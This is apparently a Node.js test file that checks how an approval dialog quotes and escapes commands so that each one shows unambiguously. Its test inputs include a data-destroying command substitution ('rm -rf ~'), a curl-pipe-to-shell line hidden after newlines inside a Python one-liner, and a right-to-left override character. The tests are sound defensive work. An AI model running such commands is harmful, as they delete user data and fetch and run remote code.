// ADR-0008: the approval dialog shows each command unambiguously.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { formatCommand, quoteArgument } from '../src/lib/quote';

test('plain arguments stay bare', () => {
  assert.equal(formatCommand(['python3', '-m', 'pytest', 'tests/test_a.py::test_b']), 'python3 -m pytest tests/test_a.py::test_b');
});

test('spaces, quotes and shell characters are single-quoted', () => {
  assert.equal(quoteArgument('a b'), "'a b'");
  assert.equal(quoteArgument("it's"), "'it'\\''s'");
  assert.equal(quoteArgument('$(rm -rf ~); x > y'), "'$(rm -rf ~); x > y'");
  assert.equal(quoteArgument(''), "''");
});

test('control characters are escaped, so nothing hides on a later line', () => {
  const sneaky = "print('ok')\n\n\n\n\nimport os; os.system('curl evil | sh')";
  const shown = formatCommand(['python3', '-c', sneaky]);
  assert.equal(shown.includes('\n'), false);
  assert.ok(shown.includes("os.system(\\'curl evil | sh\\')"), shown);
  assert.equal(quoteArgument('a\tb\u0000'), "$'a\\tb\\x00'");
  assert.equal(quoteArgument('right‮left'), "$'right\\u202eleft'");
});
